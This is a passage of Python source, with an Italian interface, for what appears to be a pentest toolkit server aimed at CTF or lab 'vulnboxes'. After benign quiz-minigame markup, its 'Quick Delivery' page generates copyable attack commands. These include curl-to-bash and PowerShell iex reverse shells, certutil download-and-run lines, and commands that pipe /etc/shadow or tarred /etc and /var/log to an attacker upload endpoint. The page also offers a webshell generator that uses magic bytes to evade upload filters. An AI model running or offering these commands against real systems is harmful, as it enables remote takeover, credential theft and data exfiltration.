.quiz-settings-foot{{padding:15px 18px;border-top:1px solid var(--border);display:flex;gap:9px}}.quiz-settings-foot .quiz-btn{{flex:1}}
.quiz-scrim{{position:fixed;inset:45px 0 0;background:rgba(0,0,0,.55);z-index:110;display:none}}.quiz-scrim.open{{display:block}}
.quiz-empty{{text-align:center;color:var(--text2);align-self:center}}.quiz-empty h2{{color:var(--text);margin-bottom:8px}}.quiz-back{{color:var(--text2);text-decoration:none;font-size:12px}}.quiz-back:hover{{color:var(--accent)}}
@media(max-width:768px){{body{{overflow:auto}}.quiz-app{{height:calc(100dvh - 86px);min-height:520px}}.quiz-top{{grid-template-columns:1fr auto;padding:9px 12px}}.quiz-title{{font-size:12px}}.quiz-progress{{display:none}}.quiz-score{{font-size:11px}}.quiz-stage{{padding:24px 14px}}.quiz-card{{align-self:flex-start}}.quiz-question{{font-size:22px;margin-bottom:20px}}.quiz-options{{grid-template-columns:1fr}}.quiz-option{{padding:13px;font-size:13px}}.quiz-inline-input{{width:min(100%,280px);margin:.3em 0}}.quiz-nav{{padding:8px 12px}}.quiz-arrow{{width:46px;height:42px}}.quiz-settings{{inset:0 auto 0 0}}.quiz-scrim{{inset:0}}.quiz-meta{{margin-bottom:12px}}.quiz-chip{{font-size:10px}}}}
@media(max-width:420px){{.quiz-title{{display:none}}.quiz-question{{font-size:19px}}.quiz-stage{{padding-top:18px}}.quiz-nav-status>span{{display:none}}}}
</style>

<main class="quiz-app" id="quiz-app">
  <header class="quiz-top">
    <div class="quiz-left">
      <button class="quiz-icon" id="quiz-settings-open" type="button" aria-label="Configura minigame" title="Configura">&#8942;</button>
      <span class="quiz-title">PET // PENTEST MINIGAME</span>
      <a class="quiz-back" id="quiz-back" href="/pet">&larr; Pet</a>
    </div>
    <div class="quiz-progress" id="quiz-progress">Domanda 1 / 10</div>
    <div class="quiz-score" id="quiz-score">0 risposte</div>
  </header>
  <section class="quiz-stage" id="quiz-stage"></section>
  <footer class="quiz-nav">
    <button class="quiz-arrow" id="quiz-prev" type="button" aria-label="Domanda precedente">&#8592;</button>
    <div class="quiz-nav-status"><span>Usa le frecce per navigare</span><div class="quiz-dots" id="quiz-dots"></div></div>
    <button class="quiz-arrow" id="quiz-next" type="button" aria-label="Domanda successiva">&#8594;</button>
  </footer>
</main>
<div class="quiz-scrim" id="quiz-scrim"></div>
<aside class="quiz-settings" id="quiz-settings" aria-hidden="true">
  <div class="quiz-settings-head"><h2>Configura sessione</h2><button class="quiz-icon" id="quiz-settings-close" type="button" aria-label="Chiudi">&times;</button></div>
  <div class="quiz-settings-body">
    <div class="quiz-field"><label for="quiz-count">Numero di domande</label><input class="quiz-number" id="quiz-count" type="number" min="1" max="500" value="10"></div>
    <div class="quiz-field"><span class="quiz-label">Categorie</span><div class="quiz-checks" id="quiz-categories"></div></div>
    <div class="quiz-field"><span class="quiz-label">Livello</span><div class="quiz-checks" id="quiz-levels"></div></div>
    <div class="quiz-field"><span class="quiz-label">Tipo</span><div class="quiz-checks" id="quiz-types"></div></div>
  </div>
  <div class="quiz-settings-foot"><button class="quiz-btn" id="quiz-select-all" type="button">Seleziona tutto</button><button class="quiz-btn primary" id="quiz-start" type="button">Nuova sessione</button></div>
</aside>

<script id="quiz-data" type="application/json">{payload}</script>
<script>
(function(){{
'use strict';
var DATA=JSON.parse(document.getElementById('quiz-data').textContent);
var BANK=Array.isArray(DATA.questions)?DATA.questions:[];
var app=document.getElementById('quiz-app'),stage=document.getElementById('quiz-stage');
var settings=document.getElementById('quiz-settings'),scrim=document.getElementById('quiz-scrim');
var session=[],position=0,responses={{}};
var labels={{multiple_choice:'Scelta multipla',completion:'Completamento'}};
var baseMeta=document.querySelector('meta[name="base-path"]');
var base=baseMeta?baseMeta.content:'/';document.getElementById('quiz-back').href=base+'pet';

function unique(key){{return BANK.map(function(q){{return q[key];}}).filter(function(v,i,a){{return a.indexOf(v)===i;}});}}
function escText(value){{return value==null?'':String(value);}}
function shuffle(items){{var a=items.slice();for(var i=a.length-1;i>0;i--){{var j=Math.floor(Math.random()*(i+1)),t=a[i];a[i]=a[j];a[j]=t;}}return a;}}
function checkbox(container,value,name,checked){{var label=document.createElement('label');label.className='quiz-check';var input=document.createElement('input');input.type='checkbox';input.value=value;input.name=name;input.checked=checked;var span=document.createElement('span');span.textContent=value;label.append(input,span);container.appendChild(label);}}
function buildSettings(){{
  var saved={{}};try{{saved=JSON.parse(localStorage.getItem('sl_quiz_settings')||'{{}}');}}catch(e){{}}
  if(saved.schemaVersion!==DATA.schema_version){{saved={{levels:['Base'],types:['multiple_choice','completion']}};}}
  if(saved.types&&saved.types.indexOf('open_text')>=0){{saved.types=saved.types.filter(function(v){{return v!=='open_text';}});saved.types.push('completion');}}
  document.getElementById('quiz-count').value=Math.max(1,Math.min(500,parseInt(saved.count||DATA.default_question_count||10)));
  var cats=unique('category'),levels=['Base','Intermedio','Avanzato','EXTREME'],types=['multiple_choice','completion'];
  cats.forEach(function(v){{checkbox(document.getElementById('quiz-categories'),v,'category',!saved.categories||saved.categories.indexOf(v)>=0);}});
  levels.forEach(function(v){{checkbox(document.getElementById('quiz-levels'),v,'level',saved.levels?saved.levels.indexOf(v)>=0:v==='Base');}});
  types.forEach(function(v){{checkbox(document.getElementById('quiz-types'),v,'type',!saved.types||saved.types.indexOf(v)>=0);var all=document.querySelectorAll('input[name=type]');all[all.length-1].nextSibling.textContent=labels[v];}});
}}
function selected(name){{return Array.from(document.querySelectorAll('input[name="'+name+'"]:checked')).map(function(x){{return x.value;}});}}
function openSettings(){{settings.classList.add('open');scrim.classList.add('open');settings.setAttribute('aria-hidden','false');}}
function closeSettings(){{settings.classList.remove('open');scrim.classList.remove('open');settings.setAttribute('aria-hidden','true');}}
function balancedPick(pool,count){{
  var picked=[],used={{}},groups={{}};shuffle(pool).forEach(function(q){{(groups[q.category]||(groups[q.category]=[])).push(q);}});
  var keys=shuffle(Object.keys(groups));while(picked.length<count){{var advanced=false;for(var i=0;i<keys.length&&picked.length<count;i++){{var list=groups[keys[i]];while(list.length&&used[list[0].id])list.shift();if(list.length){{var q=list.shift();picked.push(q);used[q.id]=1;advanced=true;}}}}if(!advanced)break;}}
  // Se entrambi i tipi sono richiesti, garantisce una sessione realmente mista quando possibile.
  if(count>1){{
    ['multiple_choice','completion'].forEach(function(type){{
      if(pool.some(function(q){{return q.type===type;}}) && !picked.some(function(q){{return q.type===type;}})){{
        var replacement=shuffle(pool).find(function(q){{return q.type===type&&!used[q.id];}});
        if(replacement){{
          used[picked[picked.length-1].id]=0;
          picked[picked.length-1]=replacement;
          used[replacement.id]=1;
        }}
      }}
    }});
  }}
  return shuffle(picked);
}}
function startSession(){{
  var categories=selected('category'),levels=selected('level'),types=selected('type');
  if(!categories.length||!levels.length||!types.length){{alert('Seleziona almeno una categoria, un livello e un tipo.');return;}}
  var pool=BANK.filter(function(q){{return categories.indexOf(q.category)>=0&&levels.indexOf(q.difficulty)>=0&&types.indexOf(q.type)>=0;}});
  if(!pool.length){{alert('Nessuna domanda corrisponde ai filtri.');return;}}
  var count=Math.max(1,Math.min(pool.length,parseInt(document.getElementById('quiz-count').value)||10));
  localStorage.setItem('sl_quiz_settings',JSON.stringify({{schemaVersion:DATA.schema_version,count:count,categories:categories,levels:levels,types:types}}));
  session=balancedPick(pool,count);position=0;responses={{}};closeSettings();render();
}}
function setNode(tag,className,text){{var n=document.createElement(tag);if(className)n.className=className;if(text!==undefined)n.textContent=text;return n;}}
function normalizeAnswer(value){{return String(value||'').trim().toLocaleLowerCase('it').replace(/\\s+/g,' ');}}
function completionIsCorrect(q,value){{var accepted=Array.isArray(q.accepted_answers)&&q.accepted_answers.length?q.accepted_answers:[q.answer];return accepted.some(function(answer){{return normalizeAnswer(answer)===normalizeAnswer(value);}});}}
function renderFeedback(parent,q,response){{
  var box=setNode('div','quiz-feedback '+(response.correct===false?'bad':'good'));
  if(q.type==='multiple_choice'){{
    var choice=q.choices[response.selected];box.appendChild(setNode('h3','',response.correct?'Risposta corretta':'Risposta errata'));
    box.appendChild(setNode('p','',choice&&choice.explanation?choice.explanation:q.explanation));
    if(!response.correct){{var correct=q.choices.find(function(c){{return c.correct;}});var p=setNode('p');p.appendChild(setNode('strong','','Risposta corretta: '));p.appendChild(document.createTextNode(correct?correct.text:q.answer));box.appendChild(p);}}
  }}else{{
    box.appendChild(setNode('h3','',response.correct?'Completamento corretto':'Completamento errato'));
    var solution=setNode('p');solution.appendChild(setNode('strong','','Risposta: '));solution.appendChild(document.createTextNode(q.answer));box.appendChild(solution);
    var why=setNode('p');why.appendChild(setNode('strong','','Perché: '));why.appendChild(document.createTextNode(q.explanation));box.appendChild(why);
    if(q.reference_answer){{var full=setNode('p');full.appendChild(setNode('strong','','Testo completo: '));full.appendChild(document.createTextNode(q.reference_answer));box.appendChild(full);}}
  }}
  parent.appendChild(box);
}}
function render(){{
  stage.innerHTML='';
  if(!BANK.length){{var empty=setNode('div','quiz-empty');empty.appendChild(setNode('h2','','Minigame non disponibile'));empty.appendChild(setNode('p','',DATA.load_error||'Nessuna domanda valida nel JSON.'));stage.appendChild(empty);document.getElementById('quiz-prev').disabled=true;document.getElementById('quiz-next').disabled=true;return;}}
  if(!session.length){{startSession();return;}}
  var q=session[position],response=responses[q.id]||(responses[q.id]={{answered:false,draft:''}}),card=setNode('article','quiz-card');
  var meta=setNode('div','quiz-meta');[['quiz-chip id','ID #'+q.id],['quiz-chip',q.category],['quiz-chip',q.topic],['quiz-chip level',q.difficulty],['quiz-chip',labels[q.type]||q.type]].forEach(function(x){{meta.appendChild(setNode('span',x[0],x[1]));}});card.appendChild(meta);
  if(q.type==='multiple_choice'){{
    card.appendChild(setNode('h1','quiz-question',q.question));
    var options=setNode('div','quiz-options');q.choices.forEach(function(choice,index){{var button=setNode('button','quiz-option');button.type='button';var letter=setNode('span','letter',String.fromCharCode(65+index));button.append(letter,setNode('span','',choice.text));if(response.answered){{button.disabled=true;if(choice.correct)button.classList.add('correct');if(index===response.selected&&!choice.correct)button.classList.add('wrong');}}button.onclick=function(){{if(response.answered)return;response.answered=true;response.selected=index;response.correct=!!choice.correct;render();}};options.appendChild(button);}});card.appendChild(options);
  }}else{{
    var prompt=setNode('h1','quiz-question completion'),parts=String(q.question).split('____'),answerInput=document.createElement('input');
    answerInput.className='quiz-inline-input';answerInput.type='text';answerInput.autocomplete='off';answerInput.spellcheck=false;answerInput.placeholder='completa';answerInput.setAttribute('aria-label','Testo mancante');answerInput.value=response.draft||'';answerInput.disabled=response.answered;
    parts.forEach(function(part,index){{prompt.appendChild(document.createTextNode(part));if(index<parts.length-1)prompt.appendChild(index===0?answerInput:document.createTextNode('____'));}});card.appendChild(prompt);
    answerInput.addEventListener('input',function(){{response.draft=answerInput.value;}});
    if(!response.answered){{var actions=setNode('div','quiz-actions');var check=setNode('button','quiz-btn primary','Verifica risposta');check.type='button';check.onclick=function(){{response.draft=answerInput.value;if(!response.draft.trim()){{answerInput.focus();return;}}response.answered=true;response.correct=completionIsCorrect(q,response.draft);render();}};answerInput.addEventListener('keydown',function(event){{if(event.key==='Enter'){{event.preventDefault();check.click();}}}});actions.appendChild(check);card.appendChild(actions);setTimeout(function(){{answerInput.focus();}},0);}}
  }}
  if(response.answered)renderFeedback(card,q,response);stage.appendChild(card);stage.scrollTop=0;
  var answered=Object.keys(responses).filter(function(id){{return responses[id].answered;}}).length,graded=Object.keys(responses).filter(function(id){{return responses[id].correct!==null&&responses[id].correct!==undefined;}}),correct=graded.filter(function(id){{return responses[id].correct;}}).length;
  document.getElementById('quiz-progress').textContent='Domanda '+(position+1)+' / '+session.length;
  document.getElementById('quiz-score').textContent=answered+' risposte · '+correct+'/'+graded.length+' corrette';
  document.getElementById('quiz-prev').disabled=position===0;document.getElementById('quiz-next').disabled=position===session.length-1;
  var dots=document.getElementById('quiz-dots');dots.innerHTML='';session.forEach(function(item,i){{var d=setNode('span','quiz-dot'+(i===position?' current':'')+(responses[item.id]&&responses[item.id].answered?' done':''));dots.appendChild(d);}});
}}
buildSettings();
document.getElementById('quiz-settings-open').onclick=openSettings;document.getElementById('quiz-settings-close').onclick=closeSettings;scrim.onclick=closeSettings;
document.getElementById('quiz-start').onclick=startSession;document.getElementById('quiz-select-all').onclick=function(){{document.querySelectorAll('.quiz-settings input[type=checkbox]').forEach(function(x){{x.checked=true;}});}};
document.getElementById('quiz-prev').onclick=function(){{if(position>0){{position--;render();}}}};document.getElementById('quiz-next').onclick=function(){{if(position<session.length-1){{position++;render();}}}};
document.addEventListener('keydown',function(event){{var tag=document.activeElement&&document.activeElement.tagName;if(tag==='TEXTAREA'||tag==='INPUT')return;if(event.key==='ArrowLeft'&&position>0){{position--;render();}}if(event.key==='ArrowRight'&&position<session.length-1){{position++;render();}}if(event.key==='Escape')closeSettings();}});
if(BANK.length)startSession();else render();
}})();
</script>
"""
    return _base_html("Pentest Minigame", body, active="pet")


def _page_delivery() -> str:
    if _server is not None:
        port = _server.server_address[1]
        base = f"http://{_lhost}:{port}"
    else:
        base = "http://<LHOST>:2727"

    ps_oneliner = 'powershell -nop -c "' + REVSHELL_PS.format(
        lhost=_lhost, lport=_lport).strip() + '"'
    pywin_oneliner = REVSHELL_PYWIN.format(lhost=_lhost, lport=_lport).strip()

    def _cmd_row(cmd: str) -> str:
        esc = html.escape(cmd, quote=True)
        return (f'<div class="dc-cmd"><code class="copyable" data-copy="{esc}" '
                f'title="Clicca per copiare">{html.escape(cmd)}</code>'
                f'<button class="copy-btn" data-copy="{esc}" '
                f'title="Copia il comando">📋 copia</button></div>')

    def _os_toggle(active: str = "lin") -> str:
        lin_cls = ' class="active"' if active == "lin" else ""
        win_cls = ' class="active"' if active == "win" else ""
        return ('<span class="dc-os-toggle" title="Cambia OS target">'
                f'<button{lin_cls} onclick="slOsSwitch(this,\'lin\')"><img class="os-icon" src="/assets/linux_icon.png" alt="LIN" title="LIN"></button>'
                f'<button{win_cls} onclick="slOsSwitch(this,\'win\')"><img class="os-icon" src="/assets/windows_icon.png" alt="WIN" title="WIN"></button></span>')

    ep_cards = ""
    # (endpoint, titolo, descrizione, cmd linux, prereq linux, [cmd windows], prereq windows)
    endpoints = [
        ("upgrade", "Upgrade Shell", "Trasforma una shell instabile in una TTY interattiva (socat/python pty)",
         f"curl {base}/upgrade | bash",
         f"Prerequisito: <code>socat file:$(tty),raw,echo=0 tcp-listen:{_lport}</code>",
         [],
         "Non applicabile su Windows: cmd.exe/PowerShell non richiedono upgrade TTY. "
         "Usa direttamente la reverse shell PowerShell (card <code>/rev</code>, toggle WIN)."),
        ("upgrade2", "Upgrade In-Place", "Upgrada la shell corrente a TTY senza aprire nuove connessioni (python pty, script, expect, perl)",
         f"curl {base}/upgrade2 | bash",
         "Nessun prerequisito — eseguilo direttamente nella shell del target",
         [],
         "Non applicabile su Windows: cmd.exe/PowerShell non richiedono upgrade TTY. "
         "Usa direttamente la reverse shell PowerShell (card <code>/rev</code>, toggle WIN)."),
        ("rev", "Reverse Shell Bash", "One-liner bash per reverse shell",
         f"curl {base}/rev | bash",
         f"Prerequisito: <code>nc -lvnp {_lport}</code>",
         [f'powershell -nop -ep bypass -c "iex(iwr {base}/revps -UseBasicParsing)"',
          ps_oneliner],
         f"Prerequisito: <code>nc -lvnp {_lport}</code> — il 1° comando scarica /revps dal server, il 2° è standalone (funziona anche da cmd.exe)"),
        ("sh", "Reverse Shell Python", "One-liner Python3 per reverse shell (utile quando bash non ha /dev/tcp)",
         f"curl {base}/sh | bash",
         f"Prerequisito: <code>nc -lvnp {_lport}</code>",
         [pywin_oneliner],
         f"Prerequisito: <code>nc -lvnp {_lport}</code> e <code>python</code> installato sul target Windows (cmd.exe o PowerShell)"),
    ]
    enum_endpoints = [
        ("static/slrecon.sh", "SLRecon", "Recon automatica: nmap 2-step, web enum, service enum, report. Opzioni: ?o salva, ?ol output+loot, ?ols silenzioso+loot",
         f"curl {base}/slrecon?ol | sh -s -- TARGET",
         "Prerequisito: <code>nmap</code> installato sul target",
         [],
         "Script POSIX — solo Linux. Su Windows usa WinSeal (card qui sopra, toggle WIN).",
         "lin"),
    ]
    seal_card = f"""<div class="delivery-card">
<div class="dc-header"><span class="dc-endpoint">/linseal</span><span class="dc-endpoint">/winseal</span><span class="dc-title">LinSeal / WinSeal</span>{_os_toggle()}</div>
<div class="dc-desc">Enumerazione leggera per privilege escalation — alternativa a linpeas/winpeas, zero dipendenze, zero broken pipe. WinSeal include <b>recon file sospetti con preview del contenuto</b> (credenziali, config, chiavi) e check su privilegi, servizi, task, autorun, difese. Opzioni: <code>?o</code> salva output, <code>?ol</code> output+loot, <code>?ols</code> silenzioso+loot.</div>
<div class="dc-lin">
{_cmd_row(f"curl {base}/linseal?ol | sh")}
<div class="dc-prereq">Nessun prerequisito — POSIX sh puro</div>
</div>
<div class="dc-win" style="display:none">
{_cmd_row(f'powershell -ep bypass -c "iex(iwr {base}/winseal?ol -UseBasicParsing)"')}
{_cmd_row(f"certutil -urlcache -split -f {base}/winseal.ps1 winseal.ps1 && powershell -ep bypass -File winseal.ps1 -o -l")}
<div class="dc-prereq">Prerequisito: PowerShell 2.0+ (presente da Windows 7 in poi) — nessuna dipendenza. Il 1° comando esegue in memoria via /winseal, il 2° scarica lo script e gira anche da cmd.exe</div>
</div>
</div>\n"""
    for key, title, desc, curl_cmd, prereq, win_cmds, win_prereq in endpoints:
        win_body = "".join(_cmd_row(w) for w in win_cmds)
        if not win_body:
            win_body = '<div class="dc-win-note">Nessun comando diretto per Windows.</div>\n'
        ep_cards += f"""<div class="delivery-card">
<div class="dc-header"><span class="dc-endpoint">/{key}</span><span class="dc-title">{title}</span>{_os_toggle()}</div>
<div class="dc-desc">{desc}</div>
<div class="dc-lin">
{_cmd_row(curl_cmd)}
<div class="dc-prereq">{_prereq_html(prereq)}</div>
</div>
<div class="dc-win" style="display:none">
{win_body}<div class="dc-prereq">{_prereq_html(win_prereq)}</div>
</div>
</div>\n"""

    enum_cards = seal_card
    for key, title, desc, curl_cmd, prereq, win_cmds, win_prereq, def_os in enum_endpoints:
        if curl_cmd:
            lin_body = _cmd_row(curl_cmd)
        else:
            lin_body = '<div class="dc-win-note">Nessun comando diretto per Linux.</div>\n'
        win_body = "".join(_cmd_row(w) for w in win_cmds)
        if not win_body:
            win_body = '<div class="dc-win-note">Nessun comando diretto per Windows.</div>\n'
        lin_style = ' style="display:none"' if def_os == "win" else ""
        win_style = ' style="display:none"' if def_os == "lin" else ""
        enum_cards += f"""<div class="delivery-card">
<div class="dc-header"><span class="dc-endpoint">/{key}</span><span class="dc-title">{title}</span>{_os_toggle(def_os)}</div>
<div class="dc-desc">{desc}</div>
<div class="dc-lin"{lin_style}>
{lin_body}
<div class="dc-prereq">{_prereq_html(prereq)}</div>
</div>
<div class="dc-win"{win_style}>
{win_body}<div class="dc-prereq">{_prereq_html(win_prereq)}</div>
</div>
</div>\n"""

    ws_type_opts = ""
    for key, entry in WEBSHELL_TEMPLATES.items():
        sel = " selected" if key == "php" else ""
        ws_type_opts += f'<option value="{key}"{sel}>{html.escape(entry["label"])}</option>\n'
    ws_fmt_opts = ""
    for key, entry in WEBSHELL_FORMATS.items():
        ws_fmt_opts += f'<option value="{key}">{html.escape(str(entry["label"]))}</option>\n'

    webshell_card = f"""<h3 style="margin:24px 0 12px;color:var(--text)">WebShell to RCE</h3>
<div class="delivery-card">
<div class="dc-header"><span class="dc-endpoint">/api/webshell</span><span class="dc-title">WebShell to RCE</span></div>
<div class="dc-desc">WebShell con reverse shell integrata: appena visitata dal server web si connette al tuo listener. Con <code>?cmd=</code> esegue comandi singoli (RCE via web). Scegli il tipo, opzionalmente un formato con magic bytes per bypassare i filtri di upload (doppia estensione), e scarica il file pronto.</div>
<div style="display:flex;gap:12px;flex-wrap:wrap;align-items:center;margin:10px 0">
<label style="font-size:12px;color:var(--text2)">Tipo
<select id="ws-type" style="margin-left:6px;background:var(--surface);color:var(--accent);border:1px solid var(--border);border-radius:4px;padding:4px 8px;font-family:monospace;font-size:13px">
{ws_type_opts}</select></label>
<label style="font-size:12px;color:var(--text2)">Formato
<select id="ws-fmt" style="margin-left:6px;background:var(--surface);color:var(--accent);border:1px solid var(--border);border-radius:4px;padding:4px 8px;font-family:monospace;font-size:13px">
{ws_fmt_opts}</select></label>
<button onclick="wsDownload()" style="background:var(--surface);color:var(--accent);border:1px solid var(--border);border-radius:4px;padding:5px 14px;font-size:12px;cursor:pointer">⬇ Scarica</button>
</div>
<div class="dc-cmd"><code id="ws-url" class="copyable" onclick="slCopy(this.textContent)" title="Clicca per copiare"></code><button class="copy-btn" onclick="slCopy(document.getElementById('ws-url').textContent)" title="Copia il comando">📋 copia</button></div>
<div class="dc-prereq">{_prereq_html(f"Prerequisito: <code>socat file:$(tty),raw,echo=0 tcp-listen:{_lport}</code>")}</div>
</div>
<script>
function wsUpdate(){{
  var t=document.getElementById('ws-type').value;
  var f=document.getElementById('ws-fmt').value;
  document.getElementById('ws-url').textContent=location.origin+'/api/webshell?type='+t+'&fmt='+f;
}}
function wsDownload(){{
  var t=document.getElementById('ws-type').value;
  var f=document.getElementById('ws-fmt').value;
  window.location='/api/webshell?type='+t+'&fmt='+f;
}}
document.getElementById('ws-type').addEventListener('change',wsUpdate);
document.getElementById('ws-fmt').addEventListener('change',wsUpdate);
wsUpdate();
</script>
"""

    files = []
    if STATIC_ROOT.is_dir():
        files = sorted(f for f in STATIC_ROOT.iterdir() if f.is_file() and not f.name.startswith("."))

    file_rows = ""
    for f in files:
        name = f.name
        size = f.stat().st_size
        if size > 1_048_576:
            label = f"{size / 1_048_576:.1f} MB"
        elif size > 1024:
            label = f"{size / 1024:.1f} KB"
        else:
            label = f"{size} B"
        if name.endswith(".sh"):
            cmd = f"curl {base}/{name} | bash"
        elif name.endswith(".exe"):
            cmd = f"curl {base}/{name} -o {name}"
        else:
            cmd = f"curl {base}/{name} -o {name} && chmod +x {name}"
        _, win_cmds = _dl_cmds(base, name)
        lin_html = (f'<code class="copyable" data-copy="{html.escape(cmd, quote=True)}" '
                    f'title="Clicca per copiare">{html.escape(cmd)}</code>'
                    f'<button class="copy-btn" data-copy="{html.escape(cmd, quote=True)}" '
                    f'title="Copia il comando">📋</button>')
        win_html = "<br>".join(
            f'<code class="copyable" data-copy="{html.escape(w, quote=True)}" '
            f'title="Clicca per copiare">{html.escape(w)}</code>'
            f'<button class="copy-btn" data-copy="{html.escape(w, quote=True)}" '
            f'title="Copia il comando">📋</button>' for w in win_cmds)
        file_rows += f"""<tr>
<td class="dc-fname">{html.escape(name)}</td>
<td class="dc-fsize">{label}</td>
<td class="dc-fcmd"><div class="dc-lin">{lin_html}</div>
<div class="dc-win" style="display:none">{win_html}</div></td></tr>\n"""

    if not file_rows:
        file_rows = '<tr><td colspan="3" style="text-align:center;color:var(--text2);padding:20px">Nessun file in static/</td></tr>'

    lport_info = (
        f'LHOST: <code>{html.escape(_lhost or "?")}</code> &nbsp;|&nbsp; '
        f'LPORT: <input type="number" id="lport-val" value="{_lport}" min="1" max="65535" '
        f'style="width:70px;background:var(--surface);color:var(--accent);border:1px solid var(--border);'
        f'border-radius:4px;padding:2px 6px;font-family:monospace;font-size:13px;text-align:center">'
        f' <button onclick="setLport()" style="background:var(--surface);color:var(--accent);'
        f'border:1px solid var(--border);border-radius:4px;padding:3px 10px;font-size:11px;cursor:pointer">Applica</button>'
        f' <span id="lport-msg" style="font-size:11px;margin-left:4px"></span>'
    )

    up_lin = [
        (f'curl -F "file=@/path/to/file" {base}/upload', "Upload file singolo con multipart form"),
        (f'cat /etc/shadow | curl -X POST -d @- {base}/upload/shadow.txt', "Upload via pipe (contenuto come body)"),
        (f'curl -T /tmp/database.db {base}/upload/database.db', "Upload con PUT"),
        (f'tar czf - /etc /var/log | curl -X POST -d @- {base}/upload/exfil.tar.gz', "Esfiltra cartelle intere compressi via tar"),
    ]
    up_win = [
        (f'curl.exe -F "file=@C:\\path\\to\\file" {base}/upload', "Multipart — curl.exe (Win10+, da cmd.exe o PowerShell)"),
        (f'curl.exe -T C:\\path\\to\\file {base}/upload/file.txt', "Upload con PUT"),
        (f'type C:\\path\\to\\file | curl.exe -X POST -d @- {base}/upload/file.txt', "Upload via pipe da cmd.exe"),
        (f'powershell -c "Invoke-RestMethod -Uri {base}/upload/file.txt -Method Put -InFile C:\\path\\to\\file"', "PowerShell nativo (senza curl.exe)"),
    ]
    def _up_rows(rows) -> str:
        return "\n".join(
            _cmd_row(c) + f'<div style="color:var(--text2);font-size:12px;margin:4px 0">{lbl}</div>'
            for c, lbl in rows)
    upload_card = f"""<div class="delivery-card">
<div class="dc-header"><span class="dc-endpoint">/upload</span><span class="dc-title">Upload File</span>{_os_toggle()}</div>
<div class="dc-desc">Carica file dalla vulnbox verso la cartella <code>loot/</code> del server. I file vengono salvati con timestamp e IP sorgente.</div>
<div class="dc-lin">
{_up_rows(up_lin)}
</div>
<div class="dc-win" style="display:none">
{_up_rows(up_win)}
</div>
</div>"""

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Delivery</div>
<div class="page-title">Quick Delivery</div>
<div class="page-sub">{lport_info}</div>
<h3 style="margin:24px 0 12px;color:var(--text)">Endpoint dinamici</h3>
{ep_cards}
{webshell_card}
<h3 style="margin:24px 0 12px;color:var(--text)">Enum</h3>
{enum_cards}
<h3 style="margin:24px 0 12px;color:var(--text);display:flex;align-items:center">File statici ({len(files)})
<span class="dc-os-toggle" style="margin-left:auto" title="Cambia OS target">
<button class="active" onclick="slOsSwitchAll(this,'lin')"><img class="os-icon" src="/assets/linux_icon.png" alt="LIN" title="LIN"></button>
<button onclick="slOsSwitchAll(this,'win')"><img class="os-icon" src="/assets/windows_icon.png" alt="WIN" title="WIN"></button></span></h3>
<div class="table-scroll">
<table class="log-table" style="font-size:13px">
<thead><tr><th>File</th><th style="width:80px">Size</th><th>Comando di attivazione</th></tr></thead>
<tbody>{file_rows}</tbody>
</table>
</div>
<h3 style="margin:24px 0 12px;color:var(--text)">Upload dalla vulnbox (loot)</h3>
{upload_card}
<div style="margin-top:8px;font-size:12px;color:var(--text2)">I file sono consultabili nella sezione <a href="/loot/">Loot</a>.</div>
</div>
<script>
function slOsSwitch(btn,os){{
  var card=btn.closest('.delivery-card');
  card.querySelectorAll('.dc-os-toggle button').forEach(function(b){{b.classList.remove('active');}});
  btn.classList.add('active');
  card.querySelectorAll('.dc-lin').forEach(function(e){{e.style.display=(os==='lin')?'':'none';}});
  card.querySelectorAll('.dc-win').forEach(function(e){{e.style.display=(os==='win')?'':'none';}});
}}
function slOsSwitchAll(btn,os){{
  btn.closest('.dc-os-toggle').querySelectorAll('button').forEach(function(b){{b.classList.remove('active');}});
  btn.classList.add('active');
  var table=btn.closest('h3').nextElementSibling;
  table.querySelectorAll('.dc-lin').forEach(function(e){{e.style.display=(os==='lin')?'':'none';}});
  table.querySelectorAll('.dc-win').forEach(function(e){{e.style.display=(os==='win')?'':'none';}});
}}
function setLport(){{
  var v=document.getElementById('lport-val').value;
  var msg=document.getElementById('lport-msg');
  fetch('/api/lport',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{port:parseInt(v)}})}}
  ).then(function(r){{return r.json();}}).then(function(d){{
    if(d.ok){{msg.style.color='var(--green)';msg.textContent='Aggiornato a '+d.lport;setTimeout(function(){{location.reload();}},800);}}
    else{{msg.style.color='var(--red)';msg.textContent=d.error||'Errore';}}
  }}).catch(function(e){{msg.style.color='var(--red)';msg.textContent='Errore: '+e.message;}});
}}
document.getElementById('lport-val').addEventListener('keydown',function(e){{if(e.key==='Enter')setLport();}});
</script>"""
    return _base_html("Delivery", body, active="delivery")


def _page_catch() -> str:
    body = """\
<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Catch</div>
<div class="page-title">OOB Listeners</div>
<div class="page-sub" id="catch-sub">Listeners per conferma blind e cattura dati</div>

<div id="catch-status" style="margin:16px 0;display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:10px"></div>

<div style="margin:12px 0;display:flex;gap:10px;align-items:center;flex-wrap:wrap">
  <select id="catch-filter" style="background:var(--surface);border:1px solid var(--border);color:var(--text);padding:4px 10px;border-radius:4px;font-size:13px">
    <option value="">Tutti</option>
    <option value="tcp">TCP</option>
    <option value="dns">DNS</option>
    <option value="ftp">FTP</option>
    <option value="smb">SMB</option>
  </select>
  <label style="display:flex;align-items:center;gap:6px;color:var(--text2);font-size:13px;cursor:pointer">
    <input type="checkbox" id="catch-auto" checked> Auto-scroll
  </label>
  <button onclick="document.getElementById('catch-body').innerHTML='';window._catchReset()"
    style="background:var(--surface);border:1px solid var(--border);color:var(--text2);
    padding:4px 12px;border-radius:4px;cursor:pointer;font-size:12px">Clear</button>
  <span style="color:var(--text2);font-size:11px;margin-left:auto" id="catch-status-txt">connecting...</span>
</div>
<div class="log-table-wrap">
<table class="log-table">
<thead><tr><th style="width:70px">Ora</th><th style="width:50px">Tipo</th><th style="width:130px">Client</th><th>Evento</th></tr></thead>
<tbody id="catch-body"></tbody>
</table>
</div>
</div>
<script>
(function(){
  var offset=0;
  var tbody=document.getElementById('catch-body');
  var statusTxt=document.getElementById('catch-status-txt');
  var autoChk=document.getElementById('catch-auto');
  var filterEl=document.getElementById('catch-filter');
  var statusDiv=document.getElementById('catch-status');

  var colors={tcp:'#3fb950',dns:'#f0883e',ftp:'#a371f7',smb:'#3fb950'};

  window._catchReset=function(){offset=0;};

  function pollStatus(){
    fetch('/api/catch/status').then(function(r){return r.json();}).then(function(data){
      var h='';
      ['tcp','dns','ftp','smb'].forEach(function(t){
        var s=data[t];
        var active=s&&s.active;
